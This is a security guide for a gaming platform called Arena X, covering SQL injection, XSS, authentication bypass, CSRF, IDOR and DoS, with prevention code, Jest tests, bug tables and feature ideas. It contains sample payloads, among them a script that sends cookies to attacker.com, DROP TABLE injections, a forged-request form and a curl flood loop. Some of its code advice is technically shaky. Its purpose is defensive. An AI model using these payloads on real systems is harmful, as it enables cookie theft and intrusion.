# ARENA X - SECURITY ATTACKS, TEST CASES & PREVENTION GUIDE

## Table of Contents
1. [Critical Attacks & Vulnerabilities](#critical-attacks--vulnerabilities)
2. [Test Cases](#test-cases)
3. [Prevention Methods](#prevention-methods)
4. [Bug Cases](#bug-cases)
5. [Gaming-Focused Improvements](#gaming-focused-improvements)

---

## CRITICAL ATTACKS & VULNERABILITIES

### 1. SQL INJECTION ATTACKS

**Attack Description:**
Attacker injects malicious SQL code through input fields to access/modify database data.

**Example Attacks:**
```
Email Input: admin@example.com' OR '1'='1
Username: admin' DROP TABLE users; --
Phone: +1234567890' UNION SELECT password FROM users --
Search Query: '; DELETE FROM tournaments; --
```

**Vulnerable Endpoints:**
- POST /api/auth/register
- POST /api/auth/login
- GET /api/users/search
- GET /api/communities
- POST /api/communities/posts

**Why It Happens:**
- Direct string concatenation in queries
- Unsanitized user input passed to MongoDB queries
- No prepared statements

**Prevention:**
```javascript
// ❌ VULNERABLE
const user = await User.findOne({ email: userInput });

// ✅ SAFE
const { sanitizeInput } = require('../utils/sanitizer');
const sanitized = sanitizeInput(userInput);
const user = await User.findOne({ email: sanitized });

// ✅ BETTER - Use Zod validation
const emailSchema = z.string().email();
const email = emailSchema.parse(userInput);
const user = await User.findOne({ email });
```

**Test Case:**
```javascript
// TEST: SQL Injection in login
test('SQL Injection - Login endpoint', async () => {
  const payload = {
    identifier: "admin' OR '1'='1",
    password: "anything"
  };
  const res = await request(app)
    .post('/api/auth/login')
    .send(payload);
  
  expect(res.status).toBe(401);
  expect(res.body.message).not.toContain('MongoDB Error');
});
```

---

### 2. XSS (CROSS-SITE SCRIPTING) ATTACKS

**Attack Description:**
Attacker injects malicious JavaScript that executes in other users' browsers.

**Example Attacks:**
```javascript
// In community post text:
<script>fetch('https://attacker.com/steal?cookie='+document.cookie)</script>

// In user bio:
<img src=x onerror="alert('XSS')">

// In tournament description:
<svg onload="fetch('/api/users/me')">

// In community name:
<iframe src="javascript:alert('XSS')"></iframe>

// Stored XSS:
{
  "text": "<script>localStorage.setItem('admin', 'true')</script>"
}
```

**Vulnerable Endpoints:**
- POST /api/communities/posts (community post creation)
- POST /api/communities (community creation)
- POST /api/tournaments/create
- PATCH /api/users/profile
- POST /api/messages

**Why It Happens:**
- User input not escaped before rendering
- No Content Security Policy (CSP) headers
- innerHTML used instead of textContent
- No output encoding

**Prevention:**
```javascript
// ❌ VULNERABLE - Frontend
<div dangerouslySetInnerHTML={{ __html: userPost.text }} />

// ✅ SAFE - Frontend
<div>{userPost.text}</div>

// ❌ VULNERABLE - Backend
res.json({ data: `<h1>${userInput}</h1>` });

// ✅ SAFE - Backend (sanitize & escape)
const sanitized = sanitizeInput(userInput);
res.json({ data: sanitized });

// ✅ BETTER - Use DOMPurify (frontend)
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(userPost.text);
```

**Test Case:**
```javascript
test('XSS Prevention - Community post', async () => {
  const xssPayload = {
    text: '<script>alert("XSS")</script>'
  };
  const res = await request(app)
    .post('/api/communities/507f1f77bcf86cd799439011/posts')
    .set('Authorization', `Bearer ${token}`)
    .send(xssPayload);
  
  const post = res.body.data;
  expect(post.text).not.toContain('<script>');
  expect(post.text).toBe('&lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt;');
});
```

---

### 3. AUTHENTICATION BYPASS ATTACKS

**Attack Description:**
Attacker gains unauthorized access by bypassing authentication mechanisms.

**Example Attacks:**
```
// JWT tampering
eyJhbGciOiJub25lIn0.eyJ1c2VySWQiOiI2MjdhYzEyMzQ1Njc4OTBhYmNkZWYwIn0.

// Token expiry bypass
{"exp": 9999999999999}

// Missing auth header
GET /api/users/me (no Authorization header)

// Weak JWT secret
Secret: "123456" or "password"

// Token reuse after logout
// User logs out but old token still valid for 7 days

// OTP bypass
- Send OTP: /api/auth/send-otp
- Guess OTP: 000000, 111111, 123456, 999999
- Brute force: 6 digits = 1M combinations

// No rate limit on login
- 10,000 password guesses in 1 second

// Session fixation
- Set session ID manually in cookie
```

**Vulnerable Endpoints:**
- POST /api/auth/login
- POST /api/auth/register
- GET /api/users/me
- POST /api/auth/verify-otp

**Why It Happens:**
- Weak JWT secret
- No signature verification
- Missing token expiry checks
- No rate limiting on auth endpoints
- OTP not properly validated
- Token not invalidated on logout

**Prevention:**
```javascript
// ✅ STRONG JWT SECRET
process.env.JWT_SECRET = crypto.randomBytes(32).toString('hex');

// ✅ PROPER TOKEN VERIFICATION
const verifyToken = (token) => {
  try {
    return jwt.verify(token, process.env.JWT_SECRET, {
      algorithms: ['HS256']
    });
  } catch (err) {
    throw new Error('Invalid token');
  }
};

// ✅ RATE LIMITING
app.use('/api/auth/login', rateLimiter.limit(5, 900)); // 5 attempts/15min

// ✅ OTP VALIDATION
const isValidOTP = await otpManager.verify(phone, userOTP, 'registration_mobile');
if (!isValidOTP) throw new Error('Invalid OTP');

// ✅ TOKEN BLACKLIST ON LOGOUT
app.post('/api/auth/logout', protect, (req, res) => {
  const token = req.headers.authorization.split(' ')[1];
  tokenBlacklist.add(token);
  res.json({ success: true });
});
```

**Test Cases:**
```javascript
test('OTP Brute Force Prevention', async () => {
  // Try 100 wrong OTPs
  for (let i = 0; i < 100; i++) {
    const res = await request(app)
      .post('/api/auth/verify-otp')
      .send({
        phone: '+1234567890',
        otp: String(i).padStart(6, '0')
      });
  }
  
  // 101st attempt should be blocked
  const res = await request(app)
    .post('/api/auth/verify-otp')
    .send({
      phone: '+1234567890',
      otp: '000000'
    });
  
  expect(res.status).toBe(429);
  expect(res.body.message).toContain('Too many attempts');
});

test('Weak JWT Secret Detection', () => {
  expect(process.env.JWT_SECRET).toHaveLength(64);
  expect(/^[a-f0-9]{64}$/.test(process.env.JWT_SECRET)).toBe(true);
});

test('Token Expiry Enforcement', async () => {
  const expiredToken = jwt.sign(
    { userId: '123' },
    process.env.JWT_SECRET,
    { expiresIn: '-1h' }
  );
  
  const res = await request(app)
    .get('/api/users/me')
    .set('Authorization', `Bearer ${expiredToken}`);
  
  expect(res.status).toBe(401);
});
```

---

### 4. CSRF (CROSS-SITE REQUEST FORGERY) ATTACKS

**Attack Description:**
Attacker tricks authenticated user into making unwanted requests.

**Example Attacks:**
```html
<!-- In attacker's website -->
<img src="https://arena-x.com/api/communities/507f1f77bcf86cd799439011/join">

<!-- Or -->
<form action="https://arena-x.com/api/users/profile" method="POST">
  <input name="username" value="hacked">
  <script>document.forms[0].submit();</script>
</form>
```

**Vulnerable Endpoints:**
- POST /api/communities/:id/join
- PATCH /api/users/profile
- POST /api/tournaments
- POST /api/messages

**Prevention:**
```javascript
// ✅ CSRF TOKEN MIDDLEWARE
const csrfProtection = (req, res, next) => {
  if (['POST', 'PATCH', 'DELETE'].includes(req.method)) {
    const token = req.headers['x-csrf-token'];
    const sessionToken = req.session?.csrfToken;
    
    if (!token || token !== sessionToken) {
      return res.status(403).json({ 
        success: false, 
        message: 'CSRF token invalid' 
      });
    }
  }
  next();
};

// ✅ SAME-SITE COOKIE
app.use(cookieParser());
app.use(session({
  cookie: { 
    sameSite: 'strict',
    secure: true,
    httpOnly: true
  }
}));

// ✅ ORIGIN VERIFICATION
const originWhitelist = [
  'https://arena-x.com',
  'https://app.arena-x.com'
];

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (!originWhitelist.includes(origin)) {
    return res.status(403).json({ success: false });
  }
  next();
});
```

---

### 5. RATE LIMITING BYPASS

**Attack Description:**
Attacker bypasses rate limiting using distributed IPs or multiple accounts.

**Example Attacks:**
```
// Distributed attack
User1 (IP1): 5 requests
User2 (IP2): 5 requests
User3 (IP3): 5 requests
Total: 15 requests in seconds (bypasses per-IP limit)

// IP spoofing
X-Forwarded-For: 1.1.1.1

// Multiple accounts
Create 100 accounts, each sends 5 requests

// Bot network
1000 bots × 5 requests = 5000 requests
```

**Prevention:**
```javascript
// ✅ ACCOUNT-BASED RATE LIMITING
app.post('/api/auth/login', async (req, res, next) => {
  const { identifier } = req.body;
  
  // Rate limit by identifier (email/phone)
  const isLimited = await rateLimiter.isLimited(
    identifier.toLowerCase(), 
    'login', 
    5, 
    900
  );
  
  if (isLimited) {
    return res.status(429).json({
      success: false,
      message: 'Too many attempts. Try again in 15 minutes.'
    });
  }
});

// ✅ GLOBAL RATE LIMITING (Redis)
const globalLimit = await redis.incr('requests:global');
if (globalLimit > 10000) {
  return res.status(429).json({ success: false });
}

// ✅ USER-BASED RATE LIMITING
app.post('/api/communities/:id/posts', protect, async (req, res) => {
  const isLimited = await rateLimiter.isLimited(
    req.user._id,
    'community_posts',
    10, // 10 posts
    3600 // per hour
  );
  
  if (isLimited) {
    return res.status(429).json({
      success: false,
      message: 'You\'ve posted too many times. Try again in 1 hour.'
    });
  }
});
```

---

### 6. PRIVILEGE ESCALATION

**Attack Description:**
User elevates their permissions to admin or higher role.

**Example Attacks:**
```javascript
// Modify token
{ "role": "user" } → { "role": "admin" }

// Direct ID tampering
PATCH /api/users/admin_id/profile → modify admin's profile

// Role confusion
POST /api/admin/users?role=admin (no check if user is admin)

// Mass assignment
POST /api/users { email: "x@x.com", role: "admin", isBanned: false }
```

**Prevention:**
```javascript
// ✅ ROLE VERIFICATION
const protect = (req, res, next) => {
  const token = req.headers.authorization?.split(' ')[1];
  if (!token) return res.status(401).json({ success: false });
  
  const decoded = jwt.verify(token, process.env.JWT_SECRET);
  const user = User.findById(decoded.userId);
  
  // Role should be fetched from DB, not token
  req.user = user;
  next();
};

// ✅ ADMIN CHECK
const adminOnly = (req, res, next) => {
  if (req.user.role !== 'admin') {
    return res.status(403).json({ 
      success: false, 
      message: 'Admin access required' 
    });
  }
  next();
};

// ✅ OWNERSHIP VERIFICATION
PATCH /api/users/:id/profile (req, res) => {
  if (req.params.id !== req.user._id.toString()) {
    return res.status(403).json({ success: false });
  }
};

// ✅ WHITELIST ALLOWED FIELDS
const allowedFields = ['username', 'bio', 'avatar'];
const body = Object.keys(req.body)
  .filter(key => allowedFields.includes(key))
  .reduce((obj, key) => {
    obj[key] = req.body[key];
    return obj;
  }, {});
```

---

### 7. INSECURE DIRECT OBJECT REFERENCE (IDOR)

**Attack Description:**
Attacker accesses objects by modifying IDs in requests.

**Example Attacks:**
```
// Access another user's profile
GET /api/users/507f1f77bcf86cd799439011/profile
→ Change ID to 507f1f77bcf86cd799439012

// Delete another user's post
DELETE /api/communities/posts/507f1f77bcf86cd799439011
→ Access admin's post

// View private tournament
GET /api/tournaments/507f1f77bcf86cd799439011
→ Tournament belongs to another user
```

**Prevention:**
```javascript
// ✅ VERIFY OWNERSHIP
router.get('/:id', protect, async (req, res) => {
  const post = await CommunityPost.findById(req.params.id);
  
  if (!post) {
    return res.status(404).json({ success: false });
  }
  
  // Verify this user has access
  const isMember = post.community.members.includes(req.user._id);
  if (!isMember && post.author.toString() !== req.user._id.toString()) {
    return res.status(403).json({ success: false });
  }
  
  res.json({ success: true, data: post });
});

// ✅ USE OPAQUE IDENTIFIERS
// Instead of sequential IDs: 1, 2, 3, 4
// Use UUIDs or hashed values
const id = crypto.randomUUID();
```

---

### 8. INSECURE API ENDPOINTS

**Attack Description:**
Unauthenticated or improperly protected endpoints expose sensitive data.

**Example Attacks:**
```
// No auth check
GET /api/users/507f1f77bcf86cd799439011 (returns email, phone, password)

// Missing permission check
GET /api/admin/reports (any user can access)

// Overly exposed data
GET /api/tournaments returns: [password, ssn, bankDetails]
```

**Vulnerable Endpoints:**
- GET /api/communities (might expose email)
- GET /api/users/search (could leak user data)
- GET /api/notifications (might leak others' notifications)

**Prevention:**
```javascript
// ✅ ENDPOINT AUTH CHECK
router.get('/sensitive', protect, async (req, res) => {
  // Only authenticated users
});

// ✅ ROLE-BASED ACCESS
router.get('/admin/reports', protect, adminOnly, async (req, res) => {
  // Only admins
});

// ✅ DATA FILTERING
router.get('/:id', async (req, res) => {
  const user = await User.findById(req.params.id)
    .select('-password -email -phone'); // Exclude sensitive fields
  
  res.json({ success: true, data: user });
});

// ✅ PAGINATION ENFORCED
router.get('/users', async (req, res) => {
  const limit = Math.min(req.query.limit || 20, 100); // Max 100
  const skip = Math.max(req.query.skip || 0, 0);
  
  const users = await User.find()
    .limit(limit)
    .skip(skip);
});
```

---

### 9. LOGIC FLAWS

**Attack Description:**
Attacker exploits flaws in application logic.

**Example Attacks:**
```javascript
// Tournament double join
Join tournament → Get placed in bracket
Join again → Get duplicate slot

// Wallet manipulation
Pay $100 → Add $100 credit
Intercept response → Re-send → Add $200 credit

// Rating manipulation
Vote for team → See result immediately
Vote again → Counter doesn't increase (but database does)

// Free tournament bypass
Premium tournament: $50
Change price to: 0 in browser
Send to server → Server doesn't verify
```

**Prevention:**
```javascript
// ✅ IDEMPOTENT OPERATIONS
router.post('/tournaments/:id/join', protect, async (req, res) => {
  const entry = await TournamentEntry.findOne({
    tournament: req.params.id,
    user: req.user._id
  });
  
  // Prevent duplicate entry
  if (entry) {
    return res.status(400).json({ 
      success: false, 
      message: 'Already joined' 
    });
  }
});

// ✅ SERVER-SIDE VALIDATION
router.post('/wallet/add', protect, async (req, res) => {
  const { amount } = req.body;
  
  // Validate on server (don't trust client)
  if (amount <= 0 || amount > 1000) {
    return res.status(400).json({ success: false });
  }
  
  // Verify payment actually happened (call payment provider API)
  const payment = await stripeAPI.retrieve(req.body.paymentId);
  if (!payment || payment.status !== 'succeeded') {
    return res.status(400).json({ success: false });
  }
});

// ✅ TRANSACTIONS
router.post('/tournament/join', protect, async (req, res) => {
  const session = await mongoose.startSession();
  session.startTransaction();
  
  try {
    const entry = new TournamentEntry({ tournament, user });
    await entry.save({ session });
    
    await User.findByIdAndUpdate(
      req.user._id,
      { $inc: { balance: -50 } },
      { session }
    );
    
    await session.commitTransaction();
    res.json({ success: true });
  } catch (err) {
    await session.abortTransaction();
    res.status(500).json({ success: false });
  }
});
```

---

### 10. DENIAL OF SERVICE (DoS)

**Attack Description:**
Attacker overwhelms server with requests to make it unavailable.

**Example Attacks:**
```
// Simple DoS
for i in {1..10000}; do curl https://arena-x.com/api/users; done

// Amplification
POST /api/search with huge query
Requires 1000x processing power

// Slowloris
Send incomplete HTTP requests
Keep connections open → Exhaust server resources

// Resource exhaustion
Upload 1GB file
Generate 1M tournament results
```

**Prevention:**
```javascript
// ✅ REQUEST SIZE LIMIT
app.use(express.json({ limit: '10mb' }));

// ✅ TIMEOUT
app.use((req, res, next) => {
  req.setTimeout(30000); // 30 seconds
  next();
});

// ✅ QUERY COMPLEXITY LIMIT
const queryComplexityLimit = (req, res, next) => {
  const searchTerm = req.query.q;
  
  if (searchTerm.length > 100) {
    return res.status(400).json({ 
      success: false, 
      message: 'Query too complex' 
    });
  }
  
  next();
};

// ✅ DATABASE QUERY OPTIMIZATION
// Add indexes on frequently queried fields
db.users.createIndex({ email: 1 });
db.tournaments.createIndex({ category: 1, createdAt: -1 });

// ✅ CACHING
app.use(redis.cache({
  expire: 300 // 5 minutes
}));
```

---

## TEST CASES

### Authentication Tests

```javascript
describe('Authentication Tests', () => {
  test('Login with valid credentials', async () => {
    const res = await request(app)
      .post('/api/auth/login')
      .send({
        identifier: 'testuser@example.com',
        password: 'SecurePassword123!'
      });
    
    expect(res.status).toBe(200);
    expect(res.body.token).toBeDefined();
    expect(res.body.user.id).toBeDefined();
  });

  test('Login with invalid password', async () => {
    const res = await request(app)
      .post('/api/auth/login')
      .send({
        identifier: 'testuser@example.com',
        password: 'WrongPassword'
      });
    
    expect(res.status).toBe(401);
    expect(res.body.message).toContain('Invalid');
  });

  test('Login with non-existent user', async () => {
    const res = await request(app)
      .post('/api/auth/login')
      .send({
        identifier: 'nonexistent@example.com',
        password: 'password123'
      });
    
    expect(res.status).toBe(401);
  });

  test('OTP expires after 10 minutes', async () => {
    // Send OTP
    const res1 = await request(app)
      .post('/api/auth/send-otp')
      .send({ email: 'test@example.com', username: 'testuser' });
    
    expect(res1.status).toBe(200);
    
    // Wait 11 minutes
    jest.useFakeTimers();
    jest.advanceTimersByTime(11 * 60 * 1000);
    
    // Try to verify expired OTP
    const res2 = await request(app)
      .post('/api/auth/verify-otp')
      .send({
        email: 'test@example.com',
        otp: '123456'
      });
    
    expect(res2.status).toBe(400);
    expect(res2.body.message).toContain('expired');
  });
});
```

### XSS Prevention Tests

```javascript
describe('XSS Prevention Tests', () => {
  test('Community post sanitizes HTML tags', async () => {
    const maliciousPost = {
      text: '<script>alert("XSS")</script>'
    };
    
    const res = await request(app)
      .post('/api/communities/507f1f77bcf86cd799439011/posts')
      .set('Authorization', `Bearer ${token}`)
      .send(maliciousPost);
    
    expect(res.body.data.text).not.toContain('<script>');
  });

  test('User bio escapes HTML entities', async () => {
    const maliciousBio = {
      bio: '<img src=x onerror="alert(1)">'
    };
    
    const res = await request(app)
      .patch('/api/users/me')
      .set('Authorization', `Bearer ${token}`)
      .send(maliciousBio);
    
    expect(res.body.data.bio).not.toContain('onerror=');
  });
});
```

### Rate Limiting Tests

```javascript
describe('Rate Limiting Tests', () => {
  test('Login endpoint limits to 5 attempts per 15 minutes', async () => {
    for (let i = 0; i < 5; i++) {
      const res = await request(app)
        .post('/api/auth/login')
        .send({
          identifier: 'test@example.com',
          password: 'wrong'
        });
      expect(res.status).toBe(401);
    }
    
    // 6th attempt should be blocked
    const res = await request(app)
      .post('/api/auth/login')
      .send({
        identifier: 'test@example.com',
        password: 'wrong'
      });
    expect(res.status).toBe(429);
  });

  test('Community posts limited to 10 per hour', async () => {
    for (let i = 0; i < 10; i++) {
      await request(app)
        .post('/api/communities/507f1f77bcf86cd799439011/posts')
        .set('Authorization', `Bearer ${token}`)
        .send({ text: `Post ${i}` });
    }
    
    const res = await request(app)
      .post('/api/communities/507f1f77bcf86cd799439011/posts')
      .set('Authorization', `Bearer ${token}`)
      .send({ text: 'Post 11' });
    
    expect(res.status).toBe(429);
  });
});
```

### IDOR Tests

```javascript
describe('IDOR Prevention Tests', () => {
  test('Cannot access another user\'s profile', async () => {
    const otherUserId = '507f1f77bcf86cd799439012';
    
    const res = await request(app)
      .get(`/api/users/${otherUserId}/profile`)
      .set('Authorization', `Bearer ${token}`);
    
    expect(res.status).toBe(403);
  });

  test('Can only edit own profile', async () => {
    const otherUserId = '507f1f77bcf86cd799439012';
    
    const res = await request(app)
      .patch(`/api/users/${otherUserId}`)
      .set('Authorization', `Bearer ${token}`)
      .send({ username: 'hacked' });
    
    expect(res.status).toBe(403);
  });
});
```

---

## PREVENTION METHODS

### 1. Input Validation

```javascript
// Use Zod for validation
const createPostSchema = z.object({
  text: z.string()
    .min(1, 'Post must not be empty')
    .max(5000, 'Post too long')
    .trim()
    .transform(str => sanitizeInput(str)),
  images: z.array(z.string().url()).optional(),
  communityId: z.string().regex(/^[0-9a-f]{24}$/, 'Invalid ID')
});

// Validate before processing
const validated = createPostSchema.parse(req.body);
```

### 2. Output Encoding

```javascript
// Always escape user data before sending to client
const sanitizedPost = {
  ...post,
  text: htmlEscape(post.text),
  author: {
    name: htmlEscape(post.author.name),
    bio: htmlEscape(post.author.bio)
  }
};
```

### 3. Authentication

```javascript
// Use strong JWT secrets
process.env.JWT_SECRET = crypto.randomBytes(32).toString('hex');

// Verify on every request
app.use((req, res, next) => {
  const token = req.headers.authorization?.split(' ')[1];
  if (!token) return res.status(401).json({ success: false });
  
  const decoded = jwt.verify(token, process.env.JWT_SECRET);
  req.user = decoded;
  next();
});
```

### 4. Authorization

```javascript
// Check permissions on every endpoint
app.delete('/api/posts/:id', protect, async (req, res) => {
  const post = await Post.findById(req.params.id);
  
  // Verify ownership
  if (post.author.toString() !== req.user.id) {
    return res.status(403).json({ success: false });
  }
  
  await post.deleteOne();
  res.json({ success: true });
});
```

### 5. Rate Limiting

```javascript
// Global rate limiting
app.use(limiter.global());

// Per-endpoint rate limiting
app.post('/api/auth/login', limiter.strict(5, 900), loginHandler);
app.post('/api/communities/posts', limiter.strict(10, 3600), postHandler);
```

---

## BUG CASES

### Critical Bugs

| Bug # | Issue | Impact | Fix |
|-------|-------|--------|-----|
| B1 | OTP not deleted after verification | User can reuse OTP | Delete OTP after successful verification |
| B2 | Tournament creator can edit bracket after join | Unfair advantage | Lock bracket once first join |
| B3 | Community posts can be duplicated | Spam | Add deduplication logic |
| B4 | User profile image upload has no size limit | Server crash | Add 5MB limit |
| B5 | Tournament results not validated | Cheating possible | Verify results with 2FA |

### High Priority Bugs

| Bug # | Issue | Impact | Fix |
|-------|-------|--------|-----|
| B6 | Notifications don't check readability | Privacy leak | Filter by user permissions |
| B7 | Search doesn't paginate | Memory exhaustion | Add limit to 100 results |
| B8 | Clan member can delete clan | Data loss | Only leader/admin can delete |
| B9 | Rating system allows multiple votes | Rating manipulation | One vote per user |
| B10 | Message doesn't check recipients | Privacy breach | Verify sender & receiver match |

### Medium Priority Bugs

| Bug # | Issue | Impact | Fix |
|-------|-------|--------|-----|
| B11 | Tournament brackets don't handle byes | Logic error | Add bye handling for odd teams |
| B12 | Leaderboard cache doesn't invalidate | Stale data | Refresh every 1 hour |
| B13 | Admin can't ban user properly | Moderation fails | Cascade delete user content |
| B14 | Community description allows markup | XSS possible | HTML escape community fields |
| B15 | Wallet balance can go negative | Accounting error | Check balance before debit |

---

## GAMING-FOCUSED IMPROVEMENTS

### Current State Analysis
Your Arena X platform is a **competitive gaming social network** with tournaments, clans, and community features. Here are gaming-specific improvements:

### 1. RANKING & ELO SYSTEM

**Current Issue:** No competitive ranking system

**Improvement:**
```javascript
// Implement ELO rating system
const calculateELO = (playerRating, opponentRating, result) => {
  const K = 32; // K-factor
  const expectedScore = 1 / (1 + Math.pow(10, (opponentRating - playerRating) / 400));
  const newRating = playerRating + K * (result - expectedScore);
  return Math.round(newRating);
};

// Schema
EloRating: {
  rating: { type: Number, default: 1200 },
  wins: Number,
  losses: Number,
  winRate: Number,
  peakRating: Number,
  seasonRating: Number,
  tier: String // Bronze, Silver, Gold, Platinum, Diamond
}
```

### 2. ANTI-CHEAT SYSTEM

**Current Issue:** No verification of tournament results

**Improvement:**
```javascript
// Verify match results
const verifyMatchResult = async (match) => {
  const { winner, loser, game, timestamp } = match;
  
  // Check 1: Result from winning team only
  if (match.reportedBy !== winner._id) {
    return { valid: false, reason: 'Only winner can report' };
  }
  
  // Check 2: Both teams must confirm
  const confirmation = await match.find().where('confirmedBy').in([winner._id, loser._id]);
  
  // Check 3: Verify via game API (Riot API for League)
  const gameResult = await riotAPI.getMatchDetails(match.gameId);
  if (gameResult.winner !== winner.riotId) {
    return { valid: false, reason: 'Game API mismatch' };
  }
  
  return { valid: true };
};
```

### 3. SKILL-BASED MATCHMAKING

**Current Issue:** Any user can join any tournament

**Improvement:**
```javascript
// Matchmaking algorithm
const findMatches = async (player) => {
  const minRating = player.rating - 200;
  const maxRating = player.rating + 200;
  
  const matches = await Player.find({
    rating: { $gte: minRating, $lte: maxRating },
    lastOnline: { $gt: Date.now() - 5 * 60000 }, // Online in last 5 min
    inMatch: false,
    searchingFor: player.gameType
  }).limit(10);
  
  return matches;
};
```

### 4. SPECTATOR & REPLAY SYSTEM

**Current Issue:** No way to watch matches

**Improvement:**
```javascript
// Replay storage
ReplaySchema: {
  match: ObjectId,
  participants: [ObjectId],
  timestamp: Date,
  duration: Number,
  videoUrl: String, // Store on S3
  stats: {
    kills: [{ player, count }],
    objectives: [],
    timeline: []
  },
  spectators: [ObjectId],
  isPublic: Boolean
}

// Spectator join
router.post('/matches/:id/spectate', protect, async (req, res) => {
  const match = await Match.findById(req.params.id);
  
  if (!match.isPublic) {
    return res.status(403).json({ success: false });
  }
  
  match.spectators.push(req.user._id);
  await match.save();
  
  // Broadcast to WebSocket
  io.to(`match:${match._id}`).emit('spectator:joined', req.user.name);
});
```

### 5. TOURNAMENT BRACKET SYSTEM

**Current Issue:** Basic tournament structure

**Improvement:**
```javascript
// Proper bracket structure
BracketSchema: {
  tournament: ObjectId,
  type: String, // 'single-elimination', 'double-elimination', 'round-robin'
  rounds: [{
    number: Number,
    matches: [{
      id: String,
      team1: ObjectId,
      team2: ObjectId,
      score1: Number,
      score2: Number,
      winner: ObjectId,
      timestamp: Date
    }]
  }],
  currentRound: Number,
  status: String // 'pending', 'in-progress', 'completed'
}

// Auto-advance logic
const advanceWinner = async (match) => {
  const nextRound = match.round + 1;
  const nextMatchPosition = Math.floor(match.position / 2);
  
  const nextMatch = await Match.findOne({
    bracket: match.bracket,
    round: nextRound,
    position: nextMatchPosition
  });
  
  if (match.position % 2 === 0) {
    nextMatch.team1 = match.winner;
  } else {
    nextMatch.team2 = match.winner;
  }
  
  await nextMatch.save();
};
```

### 6. TEAM ROSTER MANAGEMENT

**Current Issue:** No team squad limits or role assignments

**Improvement:**
```javascript
// Team roster with roles
TeamRosterSchema: {
  team: ObjectId,
  tournament: ObjectId,
  roster: [{
    player: ObjectId,
    role: String, // 'ADC', 'Support', 'Mid', 'Jungle', 'Top'
    isCaptain: Boolean,
    joinedAt: Date,
    stats: {
      gamesPlayed: Number,
      averageKDA: Number,
      champions: []
    }
  }],
  maxSize: 5,
  minSize: 5,
  locked: Boolean // Can't change roster once tournament starts
}

// Validation
const isRosterValid = (roster) => {
  const roleCount = {};
  roster.forEach(player => {
    roleCount[player.role] = (roleCount[player.role] || 0) + 1;
  });
  
  // Each game needs exactly 5 players with one of each role
  const roles = ['ADC', 'Support', 'Mid', 'Jungle', 'Top'];
  return roles.every(role => roleCount[role] === 1);
};
```

### 7. LIVE MATCH UPDATES

**Current Issue:** No real-time match updates

**Improvement:**
```javascript
// WebSocket integration
io.on('connection', (socket) => {
  socket.on('join:match', (matchId) => {
    socket.join(`match:${matchId}`);
  });
  
  // Broadcast score update
  socket.on('score:update', async (data) => {
    const match = await Match.findById(data.matchId);
    match.score1 = data.score1;
    match.score2 = data.score2;
    await match.save();
    
    io.to(`match:${matchId}`).emit('score:updated', {
      score1: data.score1,
      score2: data.score2
    });
  });
});
```

### 8. STATISTICS & ANALYTICS

**Current Issue:** No detailed player stats

**Improvement:**
```javascript
// Comprehensive stats
PlayerStatsSchema: {
  player: ObjectId,
  game: String, // 'League of Legends', 'Valorant'
  season: Number,
  stats: {
    matchesPlayed: Number,
    wins: Number,
    losses: Number,
    winRate: Number,
    gamesWonInARow: Number,
    longestWinStreak: Number,
    averageKDA: Number,
    totalKills: Number,
    totalDeaths: Number,
    totalAssists: Number,
    objectivesDestroyed: Number,
    gpm: Number, // Gold per minute
    csm: Number, // Creep score per minute
    visionScore: Number
  },
  achievements: [String]
}

// Stats API
router.get('/stats/:playerId', async (req, res) => {
  const stats = await PlayerStats.findOne({ 
    player: req.params.playerId,
    season: getCurrentSeason()
  });
  
  res.json({
    success: true,
    data: {
      ...stats,
      ranking: await getPlayerRank(req.params.playerId),
      trendLastMonth: await calculateTrend(req.params.playerId)
    }
  });
});
```

### 9. COACHING & MENTORSHIP

**Current Issue:** No way for pros to coach beginners

**Improvement:**
```javascript
// Coaching sessions
CoachingSessionSchema: {
  coach: ObjectId,
  student: ObjectId,
  game: String,
  type: String, // 'Live Session', 'VOD Review', 'Strategy Session'
  scheduledAt: Date,
  duration: Number, // in minutes
  topic: String, // 'Laning', 'Teamfighting', 'Macro'
  videoUrl: String,
  notes: String,
  rating: {
    studentRating: Number,
    coachRating: Number,
    feedback: String
  },
  cost: Number,
  status: String // 'scheduled', 'completed', 'cancelled'
}

// Find coaches
router.get('/coaches', async (req, res) => {
  const coaches = await User.find({
    role: 'coach',
    rating: { $gte: req.query.minRating || 4 },
    game: req.query.game
  })
    .populate('sessions')
    .populate('ratings');
});
```

### 10. ACHIEVEMENT & BADGE SYSTEM

**Current Issue:** No gamification

**Improvement:**
```javascript
// Achievements
const ACHIEVEMENTS = {
  FIRST_WIN: {
    id: 'first_win',
    name: 'First Victory',
    description: 'Win your first ranked match',
    icon: 'trophy',
    points: 10
  },
  GOLD_RANK: {
    id: 'gold_rank',
    name: 'Gold Tier',
    description: 'Reach Gold tier',
    icon: 'gold-medal',
    points: 50
  },
  KILLSTREAK_10: {
    id: 'killstreak_10',
    name: 'Killing Spree',
    description: '10 kill streak',
    icon: 'fire',
    points: 100
  }
};

// Track achievements
const checkAchievements = async (userId, action) => {
  const user = await User.findById(userId);
  
  if (action === 'match_won') {
    if (user.stats.wins === 1) {
      await awardAchievement(userId, 'FIRST_WIN');
    }
  }
};
```

### 11. SCRIM FINDER WITH DIFFICULTY MATCHING

**Current Issue:** Generic scrim posting

**Improvement:**
```javascript
// Advanced scrim matching
ScrimSchema: {
  team1: ObjectId,
  team2: ObjectId,
  game: String,
  bestOf: Number,
  difficultyRating: Number, // 1-5
  region: String,
  scheduledFor: Date,
  status: String,
  bet: {
    amount: Number,
    winner: ObjectId,
    settled: Boolean
  },
  observers: [ObjectId]
}

// Find scrims by difficulty
router.get('/scrims/find', protect, async (req, res) => {
  const user = await User.findById(req.user._id);
  const targetDifficulty = user.rating / 250; // Normalize rating
  
  const scrims = await Scrim.find({
    difficultyRating: {
      $gte: targetDifficulty - 1,
      $lte: targetDifficulty + 1
    },
    status: 'looking'
  });
  
  res.json({ success: true, data: scrims });
});
```

### 12. COMMUNITY IMPROVEMENTS

**Current Issue:** Limited community features

**Improvements:**
```javascript
// Forum system
ForumPostSchema: {
  community: ObjectId,
  author: ObjectId,
  title: String,
  content: String,
  category: String, // 'News', 'Strategies', 'Clips', 'Looking For Team'
  tags: [String],
  upvotes: [ObjectId],
  replies: [{
    author: ObjectId,
    content: String,
    timestamp: Date,
    upvotes: [ObjectId]
  }],
  isPinned: Boolean,
  isLocked: Boolean
}

// Community events
CommunityEventSchema: {
  community: ObjectId,
  title: String,
  description: String,
  type: String, // 'Tournament', 'Scrim Night', 'Coaching Session'
  startTime: Date,
  maxParticipants: Number,
  registeredParticipants: [ObjectId],
